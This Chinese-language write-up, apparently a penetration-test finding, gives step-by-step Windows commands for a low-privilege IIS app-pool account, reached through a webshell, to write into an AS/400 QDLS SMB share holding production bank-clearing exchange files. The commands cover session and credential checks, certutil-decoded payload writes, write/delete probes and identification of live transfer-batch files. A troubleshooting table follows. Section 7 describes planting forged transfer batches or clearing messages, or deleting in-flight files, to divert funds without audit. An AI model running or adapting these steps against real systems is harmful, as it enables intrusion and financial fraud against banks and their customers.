# 低权 IIS 应用池账号经 SMB 直写 AS/400 QDLS 生产清算交换目录

## 0. 结论一句话
IBM i / AS/400 NetServer 以 SMB 共享的形式暴露 QDLS 交换树（形如 `\\<AS400_HOST>\TRANSITO`），若该共享的 ACL 授予了 Web 应用主机的应用池账号（或 Everyone）写权限，则**任何攻陷该 Web 应用的攻击者、以最低权限即可向生产清算交换队列植入伪造报文、覆盖或删除在途文件**，无需任何口令/域凭据。

## 1. 前置条件
- 已在 Windows IIS 应用主机上取得任意命令执行（aspx/jsp/php webshell、中继会话均可），身份为低权应用池账号（`iis apppool\<pool>`），非管理员、无域管哈希。
- 应用主机到 AS/400 NetServer TCP/445 可达（内网直连）。
- 应用主机上已存在指向该共享的活动 SMB 会话（业务程序启动时建立）；**无需口令**。
- 全程只写不可猜名的探针文件，判完即删；不触碰在途生产文件。

## 2. 判定主体身份与共享状态（先做，决定后续写法）
```cmd
cmd /c "whoami & net use \\<AS400_HOST>\<SHARE> & cmdkey /list"
```
判据：
- `whoami` → `iis apppool\<pool>`（低权，说明不是靠管理员身份）；
- `net use` → `Estado Conectado / Nº de conexiones 1`（英文环境 `Status Connected`）；
- `cmdkey /list` 无该目标条目 → 权限来自共享/目录 ACL，而不是存储的应用层凭据。这一条是"零凭据可写"的关键证据。

## 3. 字节无损写入（核心判据）
```cmd
echo <BASE64_PAYLOAD> > C:\Windows\Temp\zz<rand>.b64
certutil -decode C:\Windows\Temp\zz<rand>.b64 \\<AS400_HOST>\<SHARE>\<SUBDIR>\zz<rand>.TXT
dir \\<AS400_HOST>\<SHARE>\<SUBDIR>\zz<rand>.TXT
certutil -hashfile \\<AS400_HOST>\<SHARE>\<SUBDIR>\zz<rand>.TXT MD5
```
判据（三条同时成立才算真写、且字节无损）：
1. `certutil -decode` 打印 `Longitud de salida = <N>`，N == 本地载荷字节数；
2. `dir` 显示同一字节数与写入时间；
3. `certutil -hashfile ... MD5` 与本地对同一内容计算的 MD5 完全一致。

> 反例提醒：直接用 `echo text >` 写文本会因 CRLF/LF 转换导致 MD5 不一致，用它当判据会误判为"写失败"或"被篡改"。

## 4. 验证写权限覆盖面（不止一个子目录）
```cmd
echo zz<rand>_sub2_test > \\<AS400_HOST>\<SHARE>\<SUBDIR2>\zz<rand>e.TXT
dir  \\<AS400_HOST>\<SHARE>\<SUBDIR2>\zz<rand>e.TXT
del  \\<AS400_HOST>\<SHARE>\<SUBDIR2>\zz<rand>e.TXT
dir  \\<AS400_HOST>\<SHARE>\<SUBDIR2>\zz<rand>e.TXT

echo zz<rand>_root_test > \\<AS400_HOST>\<SHARE>\zz<rand>f.TXT
dir  \\<AS400_HOST>\<SHARE>\zz<rand>f.TXT
del  \\<AS400_HOST>\<SHARE>\zz<rand>f.TXT
```
判据：写入后 `dir` 可见（字节数匹配），`del` 后 `dir` 返回 `No se encuentra el archivo`（英文 `File Not Found`）。共享根目录同样可写 → 不是单个子目录的特例，而是整棵树继承的宽权限。

## 5. 定性共享承载内容（只读，决定危害等级）
```cmd
dir \\<AS400_HOST>\<SHARE>\<SUBDIR>
certutil -hashfile \\<AS400_HOST>\<SHARE>\<SUBDIR>\<EXISTING_FILE> MD5
```
典型 QDLS 交换树布局（按文件名规则识别，无需读取内容）：
- `LINK\`：出站转账批文件（BEE/BETR 类，定期生成，文件名带日期）；
- `COELSA\`（或清算机构同名目录）：每日提交的登记报文，形如 `26YYMMDDCB.341`（YY=年、MM=月、DD=日、CB.341 为报文类型），每天 00:0x 生成。

确认这两类文件在位，即可判定该共享是**真实生产清算交换队列**，而不是备份/归档目录。

## 6. 清理与收尾
```cmd
del \\<AS400_HOST>\<SHARE>\<SUBDIR>\zz<rand>*.TXT
del \\<AS400_HOST>\<SHARE>\zz<rand>*.TXT
dir \\<AS400_HOST>\<SHARE>\<SUBDIR>\zz<rand>*
dir \\<AS400_HOST>\<SHARE>\zz<rand>*
```
两个 `dir` 通配均返回 `No se encuentra el archivo` 才算干净。

## 7. 影响面（attack chain 里的位置）
该原语是"Web 应用 RCE → 内网生产系统完整性破坏"的一跳：
1. 攻陷任一以该应用池身份运行的外部 Web 应用（文件上传/反序列化/模板注入等）→ 得到最低权限命令执行；
2. 借既有的机器账号 SMB 会话直写清算交换目录；
3. 植入伪造的转账批文件 / CBU 登记报文，或删除/替换在途文件 → 清算错账、资金流向被篡改，且**应用层完全无审计**（不经过任何业务接口）。

## 8. 失败时的常见原因（排查顺序）
| 现象 | 原因 | 处理 |
|---|---|---|
| `net use` 报 53 / 67 / 系统找不到网络路径 | 445 不通、NetServer 未启动或被防火墙限制 | 换共享/换主机；确认 445 可达性 |
| `dir` 成功但写报 `Acceso denegado` | 该共享只授读，或仅在特定子目录授写 | 逐个子目录试；别急着判"不可写" |
| 写入报文件名/路径无效 | QDLS 传统命名限制（8.3、全大写） | 用 `ZZ1234~1.TXT` 风格短名 |
| 写入报共享冲突/被占用 | 目标文件正被 AS/400 作业持有 | 只写新的不可猜名文件，不覆盖在途文件 |
| 回读 MD5 不一致 | 用 echo/文本模式写入触发换行转换 | 改用 `certutil -decode` 或二进制 copy |
| 会话丢失、业务中断 | 误执行 `net use /delete`、`cmdkey /delete` | 只读用现有会话，不主动增删映射 |